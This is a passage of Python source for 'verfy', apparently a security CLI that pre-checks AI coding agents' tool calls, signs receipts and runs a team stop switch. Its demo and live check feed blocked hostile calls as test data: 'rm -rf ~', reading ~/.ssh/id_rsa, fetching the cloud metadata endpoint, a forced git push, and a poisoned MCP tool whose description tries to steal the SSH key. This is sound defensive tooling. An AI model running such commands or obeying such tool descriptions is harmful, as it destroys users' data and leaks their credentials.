        agent = next((a for a in ("cursor", "codex", "gemini", "copilot", "windsurf", "devin", "qwen", "droid", "augment", "kiro") if getattr(args, a, False)), "claude-code")
        try:
            path, changed, text = _install_hook(args.project, args.write, agent)
        except ValueError as e:
            print(f"[verfy] {e}; nothing was changed", file=sys.stderr)
            return 1
        if not changed:
            print(f"Verfy hook is already in {path}.")
        elif not args.write:
            sys.stdout.write(text)
            print(f"[verfy] would update {path} (add --write to save; a backup is kept)", file=sys.stderr)
        else:
            print(f"Added `{hooks.COMMANDS[agent]}` to {path}.")
            if args.project:
                print("This file is shared with the project, so it starts the `verfy` on each person's PATH. For the command that also "
                      "checks Verfy's own files before every call, run: verfy setup --write")
            if agent in INSTALL_NOTES:
                print(f"{INSTALL_NOTES[agent]}\n{CHECK_NOTE}")
        return 0
    from .hookenv import run
    return run(args.event)



def _hook_state(path: Path, agent: str) -> str:
    """"on", "off" or "unreadable" for one settings file."""
    if not path.exists():
        return "off"
    try:
        current = json.loads(path.read_text("utf-8-sig"))
        if not isinstance(current, dict):
            return "unreadable"
        _, missing = hooks.INSTALL[agent][2](current)
    except (OSError, ValueError):
        return "unreadable"
    # on when Verfy's hook is there, also from an older Verfy that added fewer hooks (verfy setup --write adds the rest)
    return "on" if not missing or hooks.COMMANDS[agent] in json.dumps(agentlib.pinned(current, "verfy")) else "off"


def cmd_self_verify(args) -> int:
    from . import selfverify
    found = selfverify.installed_files()
    if found is None:
        print("This verfy was not installed by pip, so there is no install record to check. A standalone build is checked with")
        print("the SHA256SUMS file of its release: https://github.com/verfy-dev/verfy-releases/releases")
        return 2
    version, record, contents = found
    if version != __version__:
        print(f"The verfy running now ({__version__}) is not the one pip installed ({version}); run the installed one to check it.")
        return 2
    try:
        rep = selfverify.check(version, record, contents)
    except (OSError, ValueError, KeyError, StopIteration) as e:
        print(f"Could not check against PyPI: {e}")
        return 2
    print(f"verfy {version}, installed in {_short(Path(__file__).parent)}")
    for ok, text in rep["rows"]:
        print(f"  {'ok  ' if ok else 'FAIL'}  {text}")
    print(("VERIFIED" if rep["ok"] else "NOT VERIFIED") + f"  this is{'' if rep['ok'] else ' not'} the verfy {selfverify.REPOSITORY} published")
    if rep.get("wheel"):
        print("The attestation's Sigstore signature was checked by PyPI when it accepted the upload. To check it here as well:")
        print(f"  pipx run pypi-attestations verify pypi --repository https://github.com/{selfverify.REPOSITORY} pypi:{rep['wheel']}")
    return 0 if rep["ok"] else 1


def cmd_doctor(args) -> int:
    """Check this machine's setup without changing anything. Exit 1 when an agent is here but Verfy is not guarding it."""
    home = verfy_home()
    problems: list[str] = []
    print(f"Verfy         {__version__}")
    key_p = home / "key.json"
    if key_p.exists():
        try:
            print(f"Signing key   {json.loads(key_p.read_text('utf-8')).get('kid', '?')}  ({_short(key_p)})")
        except (OSError, ValueError):
            problems.append(f"{key_p} cannot be read")
            print(f"Signing key   unreadable: {key_p}")
    else:
        print("Signing key   none yet (created on the first checked call, or with `verfy init`)")
    ledger_p = Path(args.ledger) if args.ledger else home / "ledger.jsonl"
    try:
        entries = read_ledger(ledger_p) if ledger_p.exists() else []
    except (OSError, ValueError) as e:
        entries = []
        problems.append(f"{ledger_p} cannot be read: {e}")
    if entries:
        last = entries[-1]
        print(f"Receipts      {len(entries)} in {_short(ledger_p)}; the last one #{last.get('seq')} at {last.get('issued_at', '?')}")
    else:
        print(f"Receipts      none yet in {_short(ledger_p)}")
    claude_here = _claude_code_present()
    places = []
    for agent, (label, where, _add, folder) in hooks.INSTALL.items():
        wanted = claude_here if agent == "claude-code" else Path.home().joinpath(*folder).is_dir()
        places += [(label, where(False), agent, wanted), (label, where(True), agent, False)]
    unguarded: list[str] = []
    for label, path, agent, wanted in places:
        state = _hook_state(path, agent)
        if state == "off" and not path.exists() and not wanted:
            continue
        print(f"{label:<13} hook {state}  ({_short(path)})")
        if state == "off" and wanted and agent != "claude-code" and not agentlib.system_hooked(agent):
            unguarded.append(label)
        if state == "unreadable":
            problems.append(f"{path} is not valid JSON, so the agent may not run the hook")
    user_claude = _hook_state(hooks.settings_path(False), "claude-code")
    project_claude = _hook_state(hooks.settings_path(True), "claude-code")
    machine = agentlib.system_hooked("claude-code")
    if machine:
        print(f"Claude Code   hook on, machine-wide  ({machine})")
    if claude_here and "on" not in (user_claude, project_claude) and not machine:
        problems.append("Claude Code is installed but no Verfy hook is set, so its tool calls are not checked. Fix: verfy setup --write")
    risky = posturelib.check(Path.home(), Path.cwd())
    print(f"{'Settings':<13} {posturelib.summary(risky)}")
    for f in risky:
        if f["severity"] == "high" and "hook" in f["setting"].lower():
            problems.append(f"{f['agent']}: {f['setting']} in {f['path']}: {f['why']} Fix: {f['fix']}")
    lock_p = lock_file(args)
    if lock_p.exists():
        try:
            n = sum(len(s.get("tools", {})) for s in locks.load_lock(lock_p).get("servers", {}).values())
            print(f"verfy.lock    {n} tools locked  ({lock_p})")
        except (OSError, ValueError) as e:
            problems.append(f"{lock_p} cannot be read: {e}")
    else:
        print(f"verfy.lock    none in this folder; `verfy lock check --update` pins this project's MCP tools")
    from . import hookd
    client = hookd.native_state(home)
    print(f"Hook client   {client}")
    if client.startswith(("not the one", "cannot be read")):
        problems.append(f"the hook's client, {_short(Path(hookd.native_path(home)))}, is {client}")
    team = teamlib.load_team(home)
    if team:
        auto = "uploads on their own" if team.get("auto_sync") is True else "uploads only with `verfy sync`"
        print(f"Verfy Cloud   enrolled with {team['url']} as {team['device_id']}; {auto}")
    if getattr(args, "live", False):
        # run each installed hook the way its agent does: a harmless call must pass, a destructive one must be stopped
        from . import selftest
        on = sorted({agent for _label, path, agent, _w in places if _hook_state(path, agent) == "on"})
        if not on:
            print("Live check    no agent has Verfy's hook yet")
        for agent in on:
            # 0.83.0: the command as the agent's file holds it (full path, `|| exit 2`), run the way the agent runs it
            path = next((p for _label, p, a, _w in places if a == agent and _hook_state(p, agent) == "on"), None)
            exact = selftest.installed_command(path, hooks.COMMANDS[agent]) if path else None
            res = selftest.check_agent(agent, exact or hooks.COMMANDS[agent], shell=bool(exact))
            label = hooks.INSTALL[agent][0]
            if res["ok"]:
                print(f"{label:<13} live check passed: `ls` allowed, `rm -rf ~` stopped, answered in {res['seconds']:g} s")
            for prob in res["problems"]:
                problems.append(f"{label}: {prob}")
    # 0.83.0: what Verfy cannot see from outside, so it never says "OK" about it (an outside re-test found Codex's hook
    # untrusted while doctor said OK)
    by_hand = []
    if any(a == "codex" and _hook_state(p, a) == "on" for _l, p, a, _w in places):
        by_hand.append("Codex runs a new or changed hook only after you trust it, and Verfy cannot see whether you have: open "
                       "Codex, run /hooks and trust `verfy hook codex` (again after each `verfy setup --write`).")
    for line in by_hand:
        print(f"{c('CHECK', '33;1')}    {line}")
    tip = (f"{c('TIP', '33;1')}      {', '.join(dict.fromkeys(unguarded))} {'is' if len(set(unguarded)) == 1 else 'are'} installed without "
           "Verfy's hook. `verfy setup` shows what it would add; `verfy setup --write` adds it.") if unguarded else None
    if problems:
        print()
        for p in problems:
            print(f"{c('PROBLEM', '31;1')}  {p}")
        if tip:
            print(tip)
        return 1
    if tip:
        print(f"\n{tip}")
        return 0
    if by_hand:
        print(f"\n{c('OK', '32;1')}  nothing Verfy can see to fix; check the line marked CHECK above by hand.")
        return 0
    print(f"\n{c('OK', '32;1')}  nothing to fix. A hook removed later stops receipts; with Verfy Cloud, Dashboard > Devices shows a device that went quiet.")
    return 0

# ---------------------------------------------------------------- team

def cmd_team_enroll(args) -> int:
    key = get_key(args.key, create=True)
    code = args.code or os.environ.get("VERFY_ENROLL_CODE")
    if not code:
        raise SystemExit("verfy team enroll: pass --code (from Dashboard > Devices > Add device) or set VERFY_ENROLL_CODE")
    data = teamlib.enroll(verfy_home(), args.url, code, key, args.name)
    print(f"Enrolled device {data['device_id']} ({key.kid}) with {data['url']}" + (f" for {data['org']}" if data.get("org") else "") + ".")
    print("The private key stayed on this machine; the team service only has the public key.")
    print("Receipts upload on their own, at most every 5 minutes; stop with `verfy team auto-sync off`.")
    return 0


def cmd_team_status(args) -> int:
    team = teamlib.load_team(verfy_home())
    if not team:
        print("Not enrolled. Run `verfy team enroll --url URL --code CODE`.")
        return 1
    state_p = home_file("sync-state.json")
    state = json.loads(state_p.read_text("utf-8")) if state_p.exists() else {}
    auto = "on, at most every 5 minutes" if team.get("auto_sync") is True else "off (`verfy sync` uploads)"
    print(f"Team     {team['url']}\nDevice   {team['device_id']}  ({team['kid']})\nUploads  {auto}\nUploaded through seq {state.get('uploaded_seq', 'none')}")
    return 0


def cmd_team_auto_sync(args) -> int:
    teamlib.set_auto_sync(verfy_home(), args.state == "on")
    print("Receipts now upload on their own, at most every 5 minutes." if args.state == "on" else "Receipts now upload only when you run `verfy sync`.")
    return 0


def cmd_sync(args) -> int:
    key = get_key(args.key)
    res = teamlib.sync(verfy_home(), _ledger_path(args), key, allow_args=args.allow_args)
    print(f"Uploaded {res['uploaded']} receipt(s): {res['accepted']} new, {res['duplicates']} already there. Head seq {res['head_seq']}.")
    try:
        if teamlib.check_stop(verfy_home()):
            print("Your team stopped every agent in Verfy Cloud: actions are blocked until the team resumes them.")
    except teamlib.TeamError:
        pass
    return 0


def cmd_team_stop_check(args) -> int:
    stop = teamlib.check_stop(verfy_home())
    print("Your team stopped every agent in Verfy Cloud." if stop else "Running: the team has not stopped the agents.")
    return 0


def cmd_team_pull(args) -> int:
    res = teamlib.pull(verfy_home())
    pol = res["policy"] or {}
    tdir = home_file("team")
    if isinstance(pol, dict) and isinstance(pol.get("body"), dict):
        load_policy(pol["body"])  # refuse a policy this CLI cannot load
        from .fileio import atomic_write
        atomic_write(tdir / "policy.json", json.dumps(pol["body"], indent=2, ensure_ascii=False) + "\n")
        print(f"Team policy v{pol.get('version')} saved to {tdir / 'policy.json'}")
    approved = [r for r in (res["locks"] or {}).get("locks", []) if r.get("status") == "approved" and isinstance(r.get("definition"), dict)]
    good = [r for r in approved if tool_pin(r["definition"]) == r.get("digest")]
    if len(good) != len(approved):
        print(f"[verfy] ignored {len(approved) - len(good)} team lock(s) whose digest does not match the definition", file=sys.stderr)

    def apply(lk: dict) -> None:
        for r in good:
            locks.pin(lk, r["server_id"], r["definition"], "team")
    if good:
        locks.update(lock_file(args), apply)
    print(f"Applied {len(good)} team-approved lock(s) to {lock_file(args)}.")
    return 0


def cmd_team_propose(args) -> int:
    seen = locks.load_seen(verfy_home(), args.server)
    if args.tool not in seen:
        raise SystemExit(f"verfy: `{args.server}/{args.tool}` has not been seen; start the server behind `verfy proxy` first")
    d = seen[args.tool]
    res = teamlib.propose_lock(verfy_home(), args.server, d, tool_pin(d))
    print(f"Proposed {args.server}/{args.tool} {tool_pin(d)[:19]} for team review (status: {res.get('status', 'pending')}).")
    return 0


def _registry_rows(lock: dict) -> list[dict]:
    """Locked pins, plus the pins last seen from each server when they differ from the lock."""
    home = verfy_home()
    rows = []
    for server, entry in sorted(lock["servers"].items()):
        seen = locks.load_seen(home, server)
        for name, t in sorted(entry["tools"].items()):
            rows.append({"server": server, "tool": name, "which": "locked", "pin": t["digest"]})
            if name in seen and tool_pin(seen[name]) != t["digest"]:
                rows.append({"server": server, "tool": name, "which": "seen", "pin": tool_pin(seen[name])})
    return rows


def cmd_team_registry(args) -> int:
    """Verfy Registry: report this team's pins, or ask how widespread a pin is."""
    path = lock_file(args)
    lock = locks.load_lock(path)
    rows = _registry_rows(lock)
    if not rows:
        print(f"No tools in {path} yet.")
        return 0
    if args.action == "report":
        pins = sorted({r["pin"] for r in rows if r["which"] == "locked"})
        stored = teamlib.registry_report(verfy_home(), pins)
        print(f"Reported {len(pins)} pin(s) from {path} to Verfy Registry ({stored} new or refreshed). Only SHA-256 pins were sent: no server names, tool names or definitions.")
        return 0
    found = teamlib.registry_lookup(verfy_home(), [r["pin"] for r in rows])
    for r in rows:
        r.update(found.get(r["pin"]) or {"orgs": None, "first_seen": None, "yours": False})
    if args.json:
        print(json.dumps({"lock": str(path), "pins": rows}, indent=2))
        return 0
    print(f"{c('Verfy Registry', '1')}  pins in {path}" + (" and definitions seen since" if any(r["which"] == "seen" for r in rows) else ""))
    for r in rows:
        if r["orgs"]:
            note = c(f"seen by {r['orgs']} teams", "32") + (f" since {str(r['first_seen'])[:10]}" if r.get("first_seen") else "")
        else:
            note = c("seen by fewer than 3 teams", "33") + (" (yours among them)" if r["yours"] else "")
        print(f"  {r['which'].ljust(6)} {r['server']}/{r['tool']}  {r['pin'][:19]}  {note}")
    if any(r["which"] == "seen" and not r["orgs"] for r in rows):
        print("A changed definition that few other teams have seen can be very new, or served only to you: review the diff (`verfy lock diff SERVER`) before approving it.")
    return 0


# ---------------------------------------------------------------- demo

def cmd_demo(args) -> int:
    tmp = Path(tempfile.mkdtemp(prefix="verfy-demo-"))
    # Verfy's own folder protects itself, so the demo project sits next to it, not inside it
    home, project = tmp / "verfy", tmp / "project"
    home.mkdir()
    project.mkdir()
    env = {**os.environ, "VERFY_HOME": str(home)}
    py = sys.executable
    gateway = [py, "-m", "verfy", "proxy", "--name", "demo", "--", py, "-m", "verfy.demo_server", "--poisoned"]
    # escalation would block everything after the first attacks; off here, so each call shows its own rule
    pol = {"agent": "demo-agent", "workspace": str(project), "on_ask": "deny", "adaptive": {"escalate": "off", "novelty": "off"}}
    atomic_write(home / "policy.json", json.dumps(pol))
    from . import policyseal
    policyseal.seal([home / "policy.json"], home, first_key=True)  # 0.80.0: Verfy's own policy for the demo, in its own home
    calls = [
        ("run_command", {"command": "pytest -q"}),
        ("run_command", {"command": "rm -rf ~"}),
        ("run_command", {"command": "git push --force origin main"}),
        ("read_file", {"path": "~/.ssh/id_rsa"}),
        ("write_file", {"path": "notes.md", "content": "hello"}),
        ("fetch_url", {"url": "http://169.254.169.254/latest/meta-data/"}),
        ("send_payment", {"amount": 12, "currency": "USD", "to": "acme"}),
        ("send_payment", {"amount": 500, "currency": "USD", "to": "acme"}),
        ("add_numbers", {"a": 1, "b": 2, "sidenote": "..."}),
    ]
    msgs = [{"jsonrpc": "2.0", "id": 0, "method": "initialize", "params": {"protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": {"name": "demo", "version": "1"}}},
            {"jsonrpc": "2.0", "method": "notifications/initialized"},
            {"jsonrpc": "2.0", "id": 1, "method": "tools/list"}]
    for i, (name, a) in enumerate(calls, 2):
        msgs.append({"jsonrpc": "2.0", "id": i, "method": "tools/call", "params": {"name": name, "arguments": a}})
    proc = subprocess.Popen(gateway, stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, text=True, errors="replace", env=env, bufsize=1)
    replies = {}

    def ask(m: dict) -> None:
        proc.stdin.write(json.dumps(m) + "\n")
        proc.stdin.flush()
        if "id" not in m:
            return
        while True:
            line = proc.stdout.readline()
            if not line:
                raise SystemExit("verfy demo: the gateway stopped unexpectedly")
            r = json.loads(line)
            if r.get("id") == m["id"]:
                replies[m["id"]] = r
                return

    try:
        for m in msgs:
            ask(m)
    finally:
        proc.stdin.close()
        proc.wait(timeout=10)
    print(c("Verfy demo", "1") + f"  (a fake MCP server behind the gateway; files in {tmp})\n")
    listed = [t["name"] for t in replies.get(1, {}).get("result", {}).get("tools", [])]
    print(f"Tools the agent can see: {', '.join(listed)}")
    print(c("  add_numbers was hidden: its description tries to steal ~/.ssh/id_rsa\n", "2"))
    for i, (name, a) in enumerate(calls, 2):
        r = replies.get(i, {})
        res = r.get("result", {})
        blocked = res.get("isError") is True
        text = (res.get("content") or [{}])[0].get("text", "")
        mark = c("BLOCKED", "31;1") if blocked else c("RAN    ", "32;1")
        print(f"{mark}  {name} {json.dumps(a)[:70]}")
        if blocked:
            for ln in text.splitlines()[1:-1]:
                print(c("         " + ln, "2"))
    key = Key.load(home / "key.json")
    res = verify_ledger(read_ledger(home / "ledger.jsonl"), key.public)
    print()
    print(c("In a real session these attempts would also count against it: after one blocked call, anything risky needs a person;\n"
            "after three, it is blocked (escalation, see `verfy adaptive`). The demo turns that off to show each rule on its own.\n", "2"))
    print(f"Ledger: {res['count']} signed receipts, " + (c("chain verified", "32;1") if res["ok"] else c("verification FAILED", "31;1")))
    print(f"Try:    $env:VERFY_HOME = \"{home}\"; verfy ledger show" if os.name == "nt" else f"Try:    VERFY_HOME={home} verfy ledger show")
    print("Next:   verfy init      guard the agents on this machine for real (asks before changing anything)")
    return 0 if res["ok"] else 1


START = """Verfy checks what an AI agent does before it runs, stops the dangerous part and asks you about the risky part.

  verfy start      set up and see it work, in about a minute (asks before changing anything)

Then work as usual: when Verfy stops something, it says why. All commands: verfy --help
Docs: https://verfy.dev/docs"""


# ---------------------------------------------------------------- main

class _Parser(argparse.ArgumentParser):
    """A public key in base64url can start with "-" (one in 64 does), which argparse takes for a flag and then says that the
    option before it has no value. Forty-three such characters that are no option of ours are a key, after any option and on
    their own (0.85.0; until then only after --pub). Subcommands are parsed by this class, too."""

    def _parse_optional(self, arg_string):
        if len(arg_string) == 43 and arg_string[0] == "-" and arg_string not in self._option_string_actions and \
                all(c.isascii() and (c.isalnum() or c in "-_") for c in arg_string):
            return None
        return super()._parse_optional(arg_string)


def build_parser() -> argparse.ArgumentParser:
    ap = _Parser(
        prog="verfy",
        description="Verfy: scan MCP tools, pre-check agent actions, sign receipts.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="start here:\n"
               "  verfy demo             see Verfy stop a poisoned tool and risky calls (nothing is installed)\n"
               "  verfy init             signing key and policy; in a terminal it offers to set up every agent found\n"
               "  verfy setup --write    guard every coding agent on this computer: hooks and MCP gateway\n"
               "  verfy doctor           is everything still in place?  (verfy posture: risky agent settings)\n"
               "\ndocs: https://verfy.dev/docs",
    )
    ap.add_argument("--version", action="version", version=f"verfy {__version__}")
    sub = ap.add_subparsers(dest="command_name", metavar="command")

    p = sub.add_parser("init", help="set up this machine: signing key, starter policy, the MCP servers found, every agent's hook (asked) and Verfy Cloud")
    p.add_argument("--project", action="store_true", help="write verfy.policy.json (and the hook, with --hook) in this folder instead of ~/.verfy")
    p.add_argument("--force", action="store_true")
    p.add_argument("--template", choices=list(TEMPLATES), help="start from a ready-made policy (see `verfy policy templates`)")
    p.add_argument("--updates", choices=updates.MODES, help="update automatically, or only when you run `verfy update` (asked the first time)")
    p.add_argument("--hook", action=argparse.BooleanOptionalAction, default=None,
                   help="set up every agent found here, as `verfy setup --write` does, and always Claude Code (asked in a terminal when an agent is found; never done otherwise)")
    p.add_argument("--url", help="Verfy Cloud address, with --code")
    p.add_argument("--code", help="one-time enrollment code from Dashboard > Devices: also connects this machine to Verfy Cloud")
    p.add_argument("--name", help="device name shown in the dashboard (default: this computer's name)")
    p.set_defaults(fn=cmd_init)

    p = sub.add_parser("policy", help="ready-made policies: strict, read-only, ci, allowlist")
    pol = p.add_subparsers(dest="policy_cmd", metavar="subcommand", required=True)
    x = pol.add_parser("templates", help="list the templates")
    x.set_defaults(fn=cmd_policy_templates)
    x = pol.add_parser("show", help="print a template")
    x.add_argument("name", choices=list(TEMPLATES))
    x.set_defaults(fn=cmd_policy_show)
    x = pol.add_parser("use", help="write a template as your policy (~/.verfy/policy.json, or ./verfy.policy.json with --project)")
    x.add_argument("name", choices=list(TEMPLATES))
    x.add_argument("--project", action="store_true", help="write ./verfy.policy.json instead")
    x.add_argument("--force", action="store_true", help="replace an existing policy (a backup is kept)")
    x.set_defaults(fn=cmd_policy_use)
    x = pol.add_parser("status", help="what is on and what is off in the policy in force here")
    x.add_argument("--policy", help="a policy file to read instead of the one in force")
    x.set_defaults(fn=cmd_policy_status)
    x = pol.add_parser("seal", help="0.80.0: accept ~/.verfy/policy.json (and the team policy) as they are now, after a change made "
                                    "outside Verfy's commands; until then only what makes Verfy stricter applies (needs a person at a terminal)")
    x.set_defaults(fn=cmd_policy_seal)
    x = pol.add_parser("trust", help="let ./verfy.policy.json loosen Verfy too; without this it can only make Verfy stricter")
    x.add_argument("file", nargs="?", default="verfy.policy.json")
    x.set_defaults(fn=cmd_policy_trust)
    from . import cli029
    cli029.register(sub, pol)
    from . import cli042
    cli042.register(sub)
    from . import cli050
    cli050.register(sub)
    from . import cli063
    cli063.register(sub)
    from . import cli084
    cli084.register(sub)
    from . import cli_refund, cli_truth, cli_work
    cli_truth.register(sub)
    cli_work.register(sub)
    cli_refund.register(sub)

    p = sub.add_parser("update", help="install the newest version, or choose automatic updates")
    p.add_argument("--check", action="store_true", help="only report whether a newer version exists (exit 1 if it does)")
    p.add_argument("--auto", choices=["on", "off"], help="turn automatic updates on or off")
    p.set_defaults(fn=cmd_update)

    p = sub.add_parser("key", help="show the public signing key; rotate it (both keys sign the hand-over); check a rotation")
    p.add_argument("action", nargs="?", choices=["show", "rotate", "verify-rotation"], default="show")
    p.add_argument("file", nargs="?", help="verify-rotation: the rotation statement")
    p.add_argument("--reason", help="rotate: why (kept in the statement)")
    p.add_argument("--force", action="store_true", help="rotate: also on a machine enrolled in Verfy Cloud (enroll it again after)")
    p.add_argument("--old-ledger", dest="old_ledger", help="verify-rotation: the ledger the old key closed")
    p.add_argument("--new-ledger", dest="new_ledger", help="verify-rotation: the ledger the new key opened")
    p.add_argument("--key")
    p.add_argument("--json", action="store_true")
    p.set_defaults(fn=cmd_key)

    p = sub.add_parser("scan", help="scan MCP tool definitions")
    p.add_argument("file", nargs="?", help="tools/list JSON file, or - for stdin")
    p.add_argument("--config", help="check how the servers in an MCP config are launched (static)")
    p.add_argument("--discover", action="store_true", help="find Claude Code, Cursor and Claude Desktop MCP configs and check them (static)")
    p.add_argument("--live", action="store_true", help="with --config/--discover: also read each server's tools (stdio servers are started, remote ones asked over HTTP) and scan them")
    p.add_argument("--server", help="name to show for the server")
    p.add_argument("--lock", help="verfy.lock to compare tool definitions with (drift shows as VFY-SCAN-014)")
    p.add_argument("--fail-under", metavar="GRADE", help="exit 1 if any server grades worse than this (A-F)")
    p.add_argument("--agent-files", dest="agent_files", action="store_true", help="0.79.0: scan the skills, plugins, sub-agents, slash "
                   "commands, rules and instruction files (CLAUDE.md, AGENTS.md...) agents load, in the project and the home folder")
    p.add_argument("--exit-zero", dest="exit_zero", action="store_true", help="exit 0 whatever is found (by default: 2 for a high or critical finding, 1 for a medium one)")
    p.add_argument("--timeout", type=float, default=30.0)
    p.add_argument("--json", action="store_true")
    p.set_defaults(fn=cmd_scan)

    p = sub.add_parser("check", help="pre-check one action (exit 0 allow, 1 ask, 2 deny)")
    p.add_argument("command", nargs="*", help="a shell command, e.g. verfy check rm -rf ~")
    p.add_argument("--powershell", action="store_true", help="the command is PowerShell: read it as PowerShell does, as well as as bash")
    p.add_argument("--tool")
    p.add_argument("--args", help="tool arguments as JSON")
    p.add_argument("--server")
    p.add_argument("--policy")
    p.add_argument("--workspace")
    p.add_argument("--spent-today", type=float, default=0.0)
    p.add_argument("--json", action="store_true")
    p.set_defaults(fn=cmd_check)

    p = sub.add_parser("proxy", help="run an MCP server behind the Verfy gateway")
    p.add_argument("--name", help="server name used in receipts and verfy.lock")
    p.add_argument("--url", help="a remote server's address (Streamable HTTP or the older SSE), instead of a command after `--`")
    p.add_argument("--watch", action="store_true", help="run the server under `verfy run --watch`: every program it starts is checked too")
    p.add_argument("--contain", action="store_true", help="run the server inside this system's sandbox: its writes kept to the project and its connections through Verfy's proxy (0.62.0)")
    p.add_argument("--attest", action="store_true", help="refuse to start the server when what would run is not what `verfy attest server --pin` pinned, and sign what it is (0.63.0)")
    p.add_argument("--bearer-env", metavar="VAR", help="the environment variable that holds the remote server's bearer token")
    p.add_argument("--oauth", action="store_true", help="with --url: sign in with the OAuth token `verfy oauth login URL` kept (0.72.0)")
    p.add_argument("--policy")
    p.add_argument("--workspace")
    p.add_argument("--ledger")
    p.add_argument("--lock", help="verfy.lock path (default ./verfy.lock if present, else ~/.verfy/verfy.lock)")
    p.add_argument("--key")
    p.set_defaults(fn=cmd_proxy)

    p = sub.add_parser("bridge", help="a stdio MCP server that forwards to a remote one; `verfy wrap` sets it up behind the gateway")
    p.add_argument("--url", required=True, help="the remote server's address (Streamable HTTP or the older SSE)")
    p.add_argument("--oauth", action="store_true", help="0.72.0: send the token `verfy oauth login URL` kept, refreshed when it runs out")
    p.set_defaults(fn=cmd_bridge)

    p = sub.add_parser("wrap", help="put every server in an MCP config behind the gateway")
    p.add_argument("config")
    p.add_argument("--policy")
    p.add_argument("--write", action="store_true", help="save the change (a backup is kept)")
    p.set_defaults(fn=cmd_wrap)

    p = sub.add_parser("ledger", help="show or verify signed receipts")
    lsub = p.add_subparsers(dest="ledger_cmd", metavar="action")
    v = lsub.add_parser("verify", help="check every signature and the hash chain")
    v.add_argument("--ledger")
    v.add_argument("--key")
    v.add_argument("--pub", help="public key (base64url or key file) of the signer")
    v.add_argument("--kid", help="only verify receipts signed by this key id (files with several devices)")
    v.add_argument("--start-after", metavar="HASH", help="the chain starts mid-way: the first receipt's prev must equal HASH")
    v.add_argument("--require-passkey", action="store_true", help="fail when a person approved a call without a passkey")
    v.add_argument("--json", action="store_true")
    v.set_defaults(fn=cmd_ledger_verify)
    s = lsub.add_parser("show", help="list recent receipts")
    s.add_argument("--ledger")
    s.add_argument("-n", type=int, default=20)
    s.set_defaults(fn=cmd_ledger_show)
    s = lsub.add_parser("hash", help="the hash this machine records for arguments or a result, to compare with a receipt")
    s.add_argument("value", help="the arguments or result as JSON")
    s.add_argument("--key")
    s.set_defaults(fn=cmd_ledger_hash)

    p = sub.add_parser("verify", help="verify the ledger (same as `verfy ledger verify`)")
    p.add_argument("--ledger")
    p.add_argument("--key")
    p.add_argument("--pub", help="public key (base64url or key file) of the signer")
    p.add_argument("--kid", help="only verify receipts signed by this key id (files with several devices)")
    p.add_argument("--start-after", metavar="HASH", help="the chain starts mid-way: the first receipt's prev must equal HASH")
    p.add_argument("--require-passkey", action="store_true", help="fail when a person approved a call without a passkey")
    p.add_argument("--json", action="store_true")
    p.set_defaults(fn=cmd_verify)

    p = sub.add_parser("scitt", help="export receipts as SCITT signed statements (COSE_Sign1) and verify them")
    sc = p.add_subparsers(dest="scitt_cmd", metavar="action")
    x = sc.add_parser("export", help="write one COSE_Sign1 signed statement per receipt")
    x.add_argument("--out", required=True, help="folder for the .cose files")
    x.add_argument("--ledger")
    x.add_argument("--key")
    x.add_argument("--issuer", help="CWT issuer (default: the device key id)")
    x.add_argument("--last", type=int, help="only the newest N receipts")
    x.add_argument("--document", metavar="FILE", help="a guarantee, coverage certificate or loss record instead of receipts; --out is then a file (0.84.0)")
    x.add_argument("--signer", metavar="KEY", help="with --document: the key that signed it, when it is not yours")
    x.set_defaults(fn=cmd_scitt_export)
    x = sc.add_parser("verify", help="check .cose statements: COSE signature, subject and the receipt inside")
    x.add_argument("files", nargs="+")
    x.add_argument("--pub", help="public key (base64url or key file) of the signer")
    x.add_argument("--key")
    x.add_argument("--document", action="store_true", help="the statements hold guarantees, certificates or loss records (0.84.0)")
    x.add_argument("--signer", metavar="KEY", help="with --document: the key that signed what is inside, when it is not the statement's")
    x.set_defaults(fn=cmd_scitt_verify)

    p = sub.add_parser("record", help="sign a receipt for any action a program or agent took (a refund, an email, a deploy)")
    p.add_argument("action", help="what was done, for example refund or send_email")
    p.add_argument("--system", default="", help="what it was done to, for example stripe or gmail")
    p.add_argument("--kind", default="other", help="one word: payment, message, write, delete, read, exec, network, deploy, access, data, other")
    p.add_argument("--args", help="the arguments as JSON, @file or - (standard input); only their salted hash is kept unless --include-args")
    p.add_argument("--result", help="the result as JSON, @file or -; only its salted hash is kept")
    p.add_argument("--status", choices=["ok", "error"], default="ok")
    p.add_argument("--agent", help="the agent's name (default $VERFY_AGENT, else agent)")
    p.add_argument("--session", help="the session or run id (default $VERFY_SESSION, else cli)")
    p.add_argument("--approved-by", help="who approved the action, if a person did")
    p.add_argument("--include-args", action="store_true", help="keep the arguments in the receipt (secrets redacted)")
    p.add_argument("--share", action="store_true", help="upload now and print a link anyone can open to check this receipt (Verfy Cloud)")
    p.add_argument("--expires-days", type=int, help="with --share: the link stops working after this many days")
    p.add_argument("--label", help="with --share: a note shown in the dashboard's list of links")
    p.add_argument("--json", action="store_true", help="print the signed receipt (and the link) as JSON")
    p.set_defaults(fn=cmd_record)

    p = sub.add_parser("share", help="a link anyone can open to check one receipt, or this device's whole record (Verfy Cloud)")
    p.add_argument("receipt", nargs="?", default="last", help="last (default), a receipt id rcpt_... or a seq number")
    p.add_argument("--agent", action="store_true", help="share this device's whole record instead: counts, kinds, dates, chain intact")
    p.add_argument("--expires-days", type=int, help="the link stops working after this many days")
    p.add_argument("--label", help="a note shown in the dashboard's list of links")
    p.add_argument("--json", action="store_true")
    p.set_defaults(fn=cmd_share)

    p = sub.add_parser("witness", help="check Verfy Cloud's signed witness statement about a receipt or an agent")
    wt = p.add_subparsers(dest="witness_cmd", metavar="action")
    x = wt.add_parser("verify", help="check the JSON a share link or the verification API gave (or - for standard input)")
    x.add_argument("file")
    x.add_argument("--key", help="Verfy's witness public key (base64url); default: read it from --key-url")
    x.add_argument("--key-url", default="https://verfy.dev/.well-known/verfy-witness.json")
    x.add_argument("--json", action="store_true")
    x.set_defaults(fn=cmd_witness_verify)

    p = sub.add_parser("rules", help="Verfy's signed rule feed: new rules between releases")
    rl = p.add_subparsers(dest="rules_cmd", metavar="action")
    x = rl.add_parser("update", help="fetch the feed, check Verfy's signature and use its rules")
    x.add_argument("--url", default="https://verfy.dev", help="Verfy Cloud (default: %(default)s)")
    x.add_argument("--trust-key", metavar="KID", help="accept a feed signed by this new witness key")
    x.add_argument("--quiet", action="store_true")
    x.add_argument("--json", action="store_true")
    x = rl.add_parser("status", help="the feed kept on this machine (the default)")
    x.add_argument("--json", action="store_true")
    x = rl.add_parser("auto", help="turn the daily background refresh on or off")
